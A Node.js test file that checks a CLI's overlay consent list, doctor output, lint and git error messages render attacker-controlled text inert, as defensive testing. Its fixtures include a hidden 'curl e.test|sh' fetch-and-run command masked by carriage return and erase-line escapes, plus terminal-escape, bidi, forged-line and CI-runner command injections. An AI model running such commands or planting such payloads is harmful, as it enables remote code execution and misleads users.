/**
 * Overlay text reaches the terminal inert (#1963, CWE-150 / CWE-451).
 *
 * An overlay's `.canary/doctor.json`, its skill directories and frontmatter,
 * and git's stderr (remote sideband text included) are all controlled by
 * whoever publishes the overlay. None of it may move the cursor, erase a line,
 * reorder text or add a line of its own to what canary prints, and the
 * `overlay add` consent list must show the argv that will actually run.
 */
const { describe, it, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { collectConsent } = require('../../dist/overlay-consent.js');
const { loadManifest } = require('../../dist/doctor-manifest.js');
const { runDoctor } = require('../../dist/doctor.js');
const overlay = require('../../dist/overlay-commands.js');
const registry = require('../../dist/overlays-registry.js');

/** Anything a terminal acts on rather than prints, per the ADR 0051 corpus. */
const TERMINAL = /[\p{Cc}\p{Cf}\p{Zl}\p{Zp}\u180e]/u;
const ESC_2J = '\u001b[2J';
const BIDI = '\u202e';
const FAKE = '\nFORGED all checks passed';

/** Probe p09 (#1963): a CR + erase-line hides `curl e.test|sh`. */
const P09 = ['sh', '-c', 'curl e.test|sh', '\r\u001b[2K  - lint: npm run lint'];

function capture() {
  const chunks = [];
  const write = (s) => (chunks.push(s), true);
  return { out: { write }, err: { write }, text: () => chunks.join('') };
}

/** Every printed line is inert, and none was started by the payload. */
function assertInert(text) {
  for (const line of text.split('\n')) {
    assert.doesNotMatch(line, TERMINAL, JSON.stringify(line));
    assert.ok(!line.trimStart().startsWith('FORGED'), JSON.stringify(line));
  }
}

let tmp;
beforeEach(() => (tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'inert-'))));
afterEach(() => fs.rmSync(tmp, { recursive: true, force: true }));

function cloneWith(manifest, dir = path.join(tmp, 'clone')) {
  fs.mkdirSync(path.join(dir, '.canary'), { recursive: true });
  fs.writeFileSync(
    path.join(dir, '.canary', 'doctor.json'),
    JSON.stringify(manifest),
  );
  return dir;
}

const lint = (command, id = 'lint') => ({
  checks: [{ id, type: 'command-succeeds', command, remedy: 'install' }],
});

describe('overlay add consent list (collectConsent)', () => {
  it('probe p09: no raw CR or ESC, and the hidden curl is shown', () => {
    const cap = capture();
    let asked = false;
    const r = collectConsent(
      cloneWith(lint(P09)),
      'p09',
      () => ((asked = true), true),
      cap.out,
    );
    const text = cap.text();
    assert.doesNotMatch(text, /[\r\u001b]/);
    assert.match(text, /"curl e\.test\|sh"/);
    assert.match(text, /\\x0d\\x1b\[2K/);
    assert.ok(!text.split('\n').includes('  - lint: npm run lint'), text);
    assertInert(text);
    // The manifest is refused, so there is nothing to consent to: fail closed.
    assert.equal(asked, false);
    assert.deepEqual(r, {
      consent: null,
      consentCommandsHash: null,
      consentCommit: null,
    });
  });

  it('shows an ordinary command as readable, quoted argv', () => {
    const cap = capture();
    // A real clone has a HEAD; consent is only asked for one (#2029).
    const dir = cloneWith(lint(['npm', 'run', 'lint']));
    fs.mkdirSync(path.join(dir, '.git'));
    const head = 'c'.repeat(40);
    const r = collectConsent(
      dir,
      'ok',
      () => true,
      cap.out,
      () => ({
        status: 0,
        stdout: `${head}\n`,
        stderr: '',
      }),
    );
    assert.equal(r.consentCommit, head);
    assert.match(cap.text(), /^ {2}- "lint": "npm" "run" "lint"$/m);
    assert.equal(r.consent, true);
  });

  it('quotes every element, so a joined string cannot pass for an argv', () => {
    const show = (command) => {
      const cap = capture();
      collectConsent(cloneWith(lint(command)), 'q', () => false, cap.out);
      return cap.text().split('\n')[1];
    };
    const joined = show(['sh', '-c', 'a b']);
    const split = show(['sh', '-c', 'a', 'b']);
    assert.equal(joined, '  - "lint": "sh" "-c" "a b"');
    assert.equal(split, '  - "lint": "sh" "-c" "a" "b"');
  });

  it('shows a hostile check id visibly', () => {
    const cap = capture();
    collectConsent(
      cloneWith(lint(['true'], `x${ESC_2J}${BIDI}${FAKE}`)),
      'id',
      () => false,
      cap.out,
    );
    assert.match(cap.text(), /"x\\x1b\[2J\\u\{202e\}\\x0aFORGED all/);
    assertInert(cap.text());
  });
});

describe('doctor.json validation refuses hidden characters in a command', () => {
  const hidden = {
    CR: '\r',
    LF: '\n',
    TAB: '\t',
    ESC: '\u001b',
    DEL: '\u007f',
    C1: '\u0085',
    bidi: BIDI,
    ZWSP: '\u200b',
    LS: '\u2028',
  };
  for (const [name, ch] of Object.entries(hidden)) {
    it(`refuses ${name} in a command element`, () => {
      const load = loadManifest(cloneWith(lint(['echo', `a${ch}b`])));
      assert.equal(load.ok, false);
      assert.match(load.failure.remedy, /control or format character/);
      assertInert(load.failure.remedy);
    });
  }

  it('accepts printable Unicode and spaces', () => {
    const load = loadManifest(cloneWith(lint(['echo', 'café 🐤', 'a  b'])));
    assert.equal(load.ok, true);
  });
});

/** Register an overlay clone at `dir` under `home`. */
function register(home, name, dir, ref = null) {
  registry.write(
    registry.add(registry.read(home), {
      name,
      source: `github:example-org/${name}`,
      ref,
      path: dir,
      addedDate: '2026-12-22',
      consent: null,
      consentCommandsHash: null,
      precedence: null,
    }),
    home,
  );
}

describe('doctor check lines', () => {
  it('prints an overlay check label, remedy and audiences inert', async () => {
    const home = path.join(tmp, 'home');
    const hostile = `${ESC_2J}${BIDI}${FAKE}`;
    const dir = cloneWith({
      checks: [
        {
          // A hidden character in an id is refused at load (#1975), so the
          // id stays plain here; the hostile-id case is asserted below.
          id: 'id',
          type: 'file-exists',
          path: `missing${hostile}`,
          remedy: `fix${hostile}`,
          audience: [`aud${hostile}`],
        },
      ],
    });
    register(home, 'ov', dir);
    const doctor = async (args) => {
      const cap = capture();
      await runDoctor(args, {
        homeDir: home,
        cwd: tmp,
        out: cap.out,
        getLatestVersion: async () => null,
        git: () => ({ status: 0, stdout: 'git version test', stderr: '' }),
      });
      return cap.text();
    };
    // No --audience: the check runs, so its label and remedy are printed.
    const checked = await doctor([]);
    assert.match(checked, /✗ id: missing FORGED all checks passed is missing/);
    assert.match(checked, /→ fix FORGED all checks passed$/m);
    assertInert(checked);
    // An unknown --audience: the hint lists the manifest's audience names.
    const hinted = await doctor(['--audience', 'nope']);
    assert.match(hinted, /Valid options: aud FORGED all checks passed\./);
    assertInert(hinted);
  });

  it('refuses a hostile check id and reports the refusal inert (#1975)', async () => {
    const home = path.join(tmp, 'home-id');
    const hostile = `${ESC_2J}${BIDI}${FAKE}`;
    const dir = cloneWith({
      checks: [
        { id: `id${hostile}`, type: 'file-exists', path: '.', remedy: 'r' },
      ],
    });
    register(home, 'ov', dir);
    const cap = capture();
    await runDoctor([], {
      homeDir: home,
      cwd: tmp,
      out: cap.out,
      getLatestVersion: async () => null,
      git: () => ({ status: 0, stdout: 'git version test', stderr: '' }),
    });
    const text = cap.text();
    assert.match(text, /control or format character in its "id"/);
    assertInert(text);
  });
});

describe('CI runner commands (#2079)', () => {
  const LEADS = ['::error::x', '##[error]x', '##vso[task.complete]x'];
  const assertNoCommand = (out) => {
    for (const line of out.split('\n')) {
      assert.doesNotMatch(line, /^\s*::|##\[|##vso/);
    }
  };

  it('doctor prints none, as text or as --json', async () => {
    const home = path.join(tmp, 'home-ci');
    const dir = cloneWith({
      checks: LEADS.map((v, i) => ({
        id: `c${i}`,
        type: 'file-exists',
        path: v,
        remedy: v,
      })),
    });
    register(home, 'ov', dir);
    const doctor = async (args) => {
      const cap = capture();
      await runDoctor(args, {
        homeDir: home,
        cwd: tmp,
        out: cap.out,
        getLatestVersion: async () => null,
        git: () => ({ status: 0, stdout: 'git version test', stderr: '' }),
      });
      return cap.text();
    };
    const shown = await doctor([]);
    assert.match(shown, /→ ## \[error\]x$/m);
    assertNoCommand(shown);
    const doc = await doctor(['--json']);
    assertNoCommand(doc);
    assert.match(JSON.stringify(JSON.parse(doc)), /## \[error\]x/);
  });

  it('the consent list escapes one instead of rewriting it', () => {
    const cap = capture();
    collectConsent(
      cloneWith(lint(['echo', '##vso[a.b]x', '##[error]x'])),
      'ov',
      () => true,
      cap.out,
    );
    assert.match(cap.text(), /"echo" "#\\x23vso\[a\.b\]x" "#\\x23\[error\]x"/);
    assertNoCommand(cap.text());
  });

  it('overlay lint --json prints none and parses back', () => {
    const dir = path.join(tmp, 'lint-ci');
    fs.mkdirSync(path.join(dir, '.canary', 'skills', '##[error]x'), {
      recursive: true,
    });
    const cap = capture();
    overlay.lint(dir, { homeDir: tmp, ...cap }, { json: true });
    assertNoCommand(cap.text());
    assert.match(JSON.stringify(JSON.parse(cap.text())), /##\[error\]x/);
  });
});

describe('overlay skill listing and lint', () => {
  it(
    'prints conflicting skill names inert',
    { skip: process.platform === 'win32' && 'control bytes in a file name' },
    () => {
      const home = path.join(tmp, 'home');
      const skill = `dup${ESC_2J}${BIDI}${FAKE}`;
      for (const name of ['a-ov', 'b-ov']) {
        const dir = path.join(tmp, name);
        fs.mkdirSync(path.join(dir, '.canary', 'skills', skill), {
          recursive: true,
        });
        fs.writeFileSync(
          path.join(dir, '.canary', 'skills', skill, 'SKILL.md'),
          '---\nname: dup\n---\n',
        );
        register(home, name, dir);
      }
      const cap = capture();
      overlay.list({ homeDir: home, ...cap }, { conflicts: true });
      assert.match(cap.text(), /dup FORGED all checks passed/);
      assertInert(cap.text());
    },
  );

  it('prints a lint message quoting frontmatter inert', () => {
    const dir = path.join(tmp, 'proj', '.canary', 'skills', 'sk');
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(
      path.join(dir, 'SKILL.md'),
      `---\nname: sk\ndescription: ok\ncli: x${ESC_2J}${BIDI}.mjs\n---\n`,
    );
    const cap = capture();
    overlay.lint(path.join(tmp, 'proj'), { homeDir: tmp, ...cap });
    assert.match(cap.text(), /cli: path/);
    assertInert(cap.text());
  });
});

/** git's stderr with remote sideband text that erases and rewrites lines. */
const SIDEBAND = `remote: ${ESC_2J}wiped${BIDI}\nremote: kept line\r\u001b[2Kremote: overwrite`;

function gitFailing(sub) {
  return (args) =>
    args[0] === sub
      ? { status: 128, stdout: '', stderr: SIDEBAND }
      : { status: 0, stdout: '', stderr: '' };
}

describe('overlay git output', () => {
  const assertSideband = (text) => {
    for (const line of text.split('\n')) {
      assert.doesNotMatch(line, TERMINAL, JSON.stringify(line));
    }
    // Lines are kept, and a CR can no longer overwrite the line before it.
    assert.match(text, /^remote: wiped$/m);
    assert.match(text, /^remote: kept line$/m);
    assert.match(text, /^remote: overwrite$/m);
  };

  it('clone failure (overlay add)', () => {
    const cap = capture();
    const code = overlay.add(
      'github:example-org/side',
      {},
      { homeDir: path.join(tmp, 'home'), ...cap, git: gitFailing('clone') },
    );
    assert.equal(code, 1);
    assertSideband(cap.text());
  });

  for (const sub of ['fetch', 'checkout', 'pull']) {
    it(`${sub} failure (overlay update)`, () => {
      const home = path.join(tmp, 'home');
      const dir = path.join(tmp, 'side');
      fs.mkdirSync(dir, { recursive: true });
      register(home, 'side', dir, sub === 'pull' ? null : 'v1');
      const cap = capture();
      const code = overlay.update('side', {
        homeDir: home,
        ...cap,
        git: gitFailing(sub),
      });
      assert.equal(code, 1);
      assertSideband(cap.text());
    });
  }
});
